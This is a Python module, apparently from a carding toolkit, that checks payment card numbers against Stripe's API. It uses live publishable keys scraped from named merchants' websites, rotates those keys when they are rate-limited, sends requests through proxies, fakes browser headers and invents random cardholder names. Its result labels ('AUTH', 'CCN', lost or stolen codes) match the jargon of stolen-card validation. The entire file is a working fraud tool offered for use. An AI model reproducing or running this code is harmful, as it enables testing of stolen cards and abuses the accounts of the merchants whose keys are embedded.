"""
Stripe Merchant Auth Gate
Creates Payment Method via Stripe API (no charge, just validation)
Uses the wp_full_stripe pattern - payment method creation validates with bank.
This is a $0 AUTH - the payment method creation itself does bank verification.

PK Keys are loaded from:
1. Hardcoded verified keys
2. Scraped keys from SCRAPED_KEYS_CONSOLIDATED.json and discovered_merchants.json
"""

import requests
import random
import json
import os
from typing import Tuple, List
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# Hardcoded verified PK keys (manually verified to work)
HARDCODED_PK_KEYS = [
    # Corrigan Funerals (Ireland)
    "pk_live_51IGU0GIHh0fd2MZ32oi6r6NEUMy1GP19UVxwpXGlx3VagMJJOS0EM4e6moTZ4TUCFdX2HLlqns5dQJEx42rvhlfg003wK95g5r",
    # Texas Southern Academy (US)
    "pk_live_51LTAH3KQqBJAM2n1ywv46dJsjQWht8ckfcm7d15RiE8eIpXWXUvfshCKKsDCyFZG48CY68L9dUTB0UsbDQe32Zn700Qe4vrX0d",
]

# Scraped PK keys from headless scraper (15 keys found)
SCRAPED_PK_KEYS = [
    "pk_live_1TiySUjG2VvU27ZhnX775lWtq4Gq45tuRo3f47l3fel2t9TuG0hHT2dc9IuyITSCdm8scWA6aQ50qIPoPZ8DZuMns009QRfWOPT",
    "pk_live_517qVRFEBuKNYj3GGrfRFn4DTvNfHqNs8CSXnjmdgbQ9qlum98lytMIwwnDlFQ6QCpBP1OBn3rNGf4lNVfR2VqMa1002t2ZLBrn",
    "pk_live_519rxIbBLZpuWXgB0tWMkQDzIQcEOK9NcqcuhikQvBPfBClfSwHy06qlla2HycyrhiQtDNptIfbpEm586nWOgEHis00kPJPonBB",
    "pk_live_51H3L9vEh71zMukUlZ51TUkmQd8PNvOO70RjDaSQMwOlliAZ5S5YtRgtuzSmKIvxRj0LcDai2JbugPEC8y5ypgADa00H85wPNhq",
    "pk_live_51HyItPCLETOQKrEUEGUsXFwI2gRvg8AxSAiaWligjY2LxCDuXqZn06El5SPzrRQALfNXQoHmXMF2LAgkCU65oUii00IYb3aJ2H",  # Amnesty.org
    "pk_live_51JkXsiH8mU0lDjNKfUaSOJqDjsE8Jo94ZWUEn4lx08s5M4j2mP5bv6JPqdeb24lpyQtceRT6xwuHv3Zgdc6uLiLk003auuaptz",
    "pk_live_51N0pC4AjSXAktWeBkBz3Zlgsse5F0Hbh4t42PcnRsW9OPUAFCivc954sJAmy8ps0FFUeJk94gMI34URHm03C7syv00E3bhU8EG",
    "pk_live_8YMXcfc10df4hQ4oo8ko1H23",
    "pk_live_BylsKC4SVafxEmGLTeTiLXS900bmJ6Mhpq",
    "pk_live_HkY6R5QMJyAK3pkyih4EShmZ",
    "pk_live_LKapnu0xEWIss4ThSIewmbWd",
    "pk_live_PIgfgtbeSSGEw3k9419FHnJE",
    "pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz",
    "pk_live_lN5LJL801g9saxveIXMBa8bc",
    "pk_live_rGOWetx6JXWfKf4dhCHfyyfc",
]


def _load_keys_from_json() -> List[str]:
    """Load additional PK keys from scraper JSON files dynamically"""
    keys = set()
    base_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    
    # Load from consolidated scraper output
    consolidated_path = os.path.join(base_dir, 'SCRAPED_KEYS_CONSOLIDATED.json')
    if os.path.exists(consolidated_path):
        try:
            with open(consolidated_path) as f:
                data = json.load(f)
                for item in data.get('stripe_pk_keys', []):
                    pk = item.get('key', item) if isinstance(item, dict) else item
                    if pk and str(pk).startswith('pk_live'):
                        keys.add(pk)
        except Exception:
            pass
    
    # Load from discovered merchants
    merchants_path = os.path.join(base_dir, 'discovered_merchants.json')
    if os.path.exists(merchants_path):
        try:
            with open(merchants_path) as f:
                data = json.load(f)
                for m in data.get('merchants', []):
                    pk = m.get('credentials', {}).get('stripe', {}).get('pk_live', '')
                    if pk and pk.startswith('pk_live'):
                        keys.add(pk)
        except Exception:
            pass
    
    return list(keys)


def _get_all_pk_keys() -> List[str]:
    """Get all available PK keys from all sources"""
    all_keys = set(HARDCODED_PK_KEYS + SCRAPED_PK_KEYS)
    all_keys.update(_load_keys_from_json())
    return list(all_keys)


# Combined keys (loaded once at module load, refreshed per call if needed)
VERIFIED_PK_KEYS = _get_all_pk_keys()

# Track failed keys this session
_failed_keys = set()


def _get_working_key() -> str:
    """Get a PK key that hasn't failed this session"""
    available = [k for k in VERIFIED_PK_KEYS if k not in _failed_keys]
    if not available:
        _failed_keys.clear()
        available = VERIFIED_PK_KEYS
    return random.choice(available)


def stripe_merchant_auth(card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                          proxy: str = None) -> Tuple[str, bool]:
    """
    Stripe auth via payment method creation.
    Creating a payment method with a PK key validates the card with the bank.
    Returns (result_message, proxy_alive)
    """
    session = requests.Session()
    session.verify = False
    
    # Apply proxy if provided
    if proxy:
        try:
            parts = proxy.split(":")
            if len(parts) == 4:
                proxy_url = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            else:
                proxy_url = f"http://{parts[0]}:{parts[1]}"
            session.proxies.update({"http": proxy_url, "https": proxy_url})
        except Exception:
            pass
    
    # Ensure 2-digit year
    if len(card_yer) == 4:
        card_yer = card_yer[2:]
    
    # Get random name
    first_names = ["John", "Jane", "Michael", "Sarah", "David", "Emma", "Chris", "Alex"]
    last_names = ["Smith", "Johnson", "Williams", "Brown", "Jones", "Davis", "Miller", "Wilson"]
    name = f"{random.choice(first_names)} {random.choice(last_names)}"
    
    # Get working PK key
    pk_key = _get_working_key()
    
    headers = {
        'authority': 'api.stripe.com',
        'accept': 'application/json',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://js.stripe.com',
        'referer': 'https://js.stripe.com/',
        'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
        'sec-ch-ua-mobile': '?1',
        'sec-ch-ua-platform': '"Android"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36',
    }
    
    data = (
        f'type=card&billing_details[name]={name}'
        f'&card[number]={card_num}&card[cvc]={card_cvc}'
        f'&card[exp_month]={card_mon}&card[exp_year]={card_yer}'
        f'&guid=NA&muid=NA&sid=NA'
        f'&payment_user_agent=stripe.js%2Fc264a67020%3B+stripe-js-v3%2Fc264a67020%3B+card-element'
        f'&key={pk_key}'
    )
    
    try:
        response = session.post('https://api.stripe.com/v1/payment_methods', 
                               headers=headers, data=data, timeout=30, verify=False)
        result = response.json()
        
        if 'error' in result:
            error = result['error']
            code = error.get('code', '')
            message = error.get('message', '')
            decline_code = error.get('decline_code', '')
            
            # Bank responses - these mean the card reached the bank
            if code == 'incorrect_cvc' or 'cvc' in message.lower() or 'security code' in message.lower():
                return "CCN - Security Code Issue", True
            elif code == 'expired_card':
                return "DECLINED - Card Expired", True
            elif code == 'incorrect_number' or 'incorrect' in message.lower():
                return "DECLINED - Invalid Card Number", False
            elif code == 'invalid_number' or 'invalid' in message.lower():
                return "DECLINED - Invalid Card", False
            elif code == 'card_declined':
                if decline_code == 'do_not_honor':
                    return "DECLINED - Do Not Honor", True
                elif decline_code == 'insufficient_funds':
                    return "DECLINED - Insufficient Funds", True
                elif decline_code in ('stolen_card', 'lost_card'):
                    return "DECLINED - Lost/Stolen Card", True
                elif decline_code == 'fraudulent':
                    return "DECLINED - Fraud Suspected", True
                elif decline_code == 'generic_decline':
                    return "DECLINED - Bank Declined", True
                elif decline_code:
                    return f"DECLINED - {decline_code}", True
                return "DECLINED - Card Declined", True
            elif 'rate limit' in message.lower():
                _failed_keys.add(pk_key)  # Mark key as rate limited
                return "DECLINED - Rate Limited", False
            elif 'unsupported' in message.lower() or 'integration' in message.lower():
                _failed_keys.add(pk_key)  # Mark key as unsupported
                return "DECLINED - Key Unsupported", False
            
            return f"DECLINED - {message[:40]}", False
        
        # Successful payment method creation = card validated by bank
        if 'id' in result and result['id'].startswith('pm_'):
            card_info = result.get('card', {})
            brand = card_info.get('brand', 'unknown').upper()
            last4 = card_info.get('last4', '****')
            country = card_info.get('country', 'XX')
            
            checks = card_info.get('checks', {})
            cvc_check = checks.get('cvc_check', 'unknown')
            
            if cvc_check == 'pass':
                return f"AUTH ✅ [{brand} ****{last4}] {country} CVV✓", True
            elif cvc_check == 'fail':
                return "CCN - CVV Failed", True
            else:
                return f"AUTH ✅ [{brand} ****{last4}] {country}", True
        
        return "DECLINED - No PM Created", False
        
    except requests.exceptions.Timeout:
        return "DECLINED - Timeout", False
    except Exception as e:
        return f"DECLINED - {str(e)[:35]}", False


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str, 
          proxy: str = None) -> Tuple[str, bool]:
    """Alias for stripe_merchant_auth - compatible with gate interface"""
    return stripe_merchant_auth(card_num, card_mon, card_yer, card_cvc, proxy)


# For transferto.py compatibility
def stripe_merchant_auth_check(card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                                site: str = None, proxy: str = None) -> Tuple[str, bool]:
    """Wrapper for use in transferto.py"""
    return stripe_merchant_auth(card_num, card_mon, card_yer, card_cvc, proxy)


def refresh_keys():
    """Refresh PK keys from JSON files (call after scraper updates)"""
    global VERIFIED_PK_KEYS
    VERIFIED_PK_KEYS = _get_all_pk_keys()
    return len(VERIFIED_PK_KEYS)


def get_key_stats() -> dict:
    """Get statistics about available PK keys"""
    return {
        "total_keys": len(VERIFIED_PK_KEYS),
        "hardcoded": len(HARDCODED_PK_KEYS),
        "scraped": len(SCRAPED_PK_KEYS),
        "dynamic_loaded": len(VERIFIED_PK_KEYS) - len(HARDCODED_PK_KEYS),
        "failed_this_session": len(_failed_keys),
        "available_now": len([k for k in VERIFIED_PK_KEYS if k not in _failed_keys])
    }


if __name__ == "__main__":
    print("Testing Stripe Merchant Auth Gate")
    print("=" * 50)
    
    # Test with a test card
    test_card = "4242424242424242|12|27|123"
    parts = test_card.split("|")
    
    import time
    start = time.time()
    result, proxy_ok = stripe_merchant_auth(parts[0], parts[1], parts[2], parts[3])
    elapsed = time.time() - start
    
    print(f"Card: {parts[0][:6]}...{parts[0][-4:]}")
    print(f"Result: {result}")
    print(f"Time: {elapsed:.2f}s")
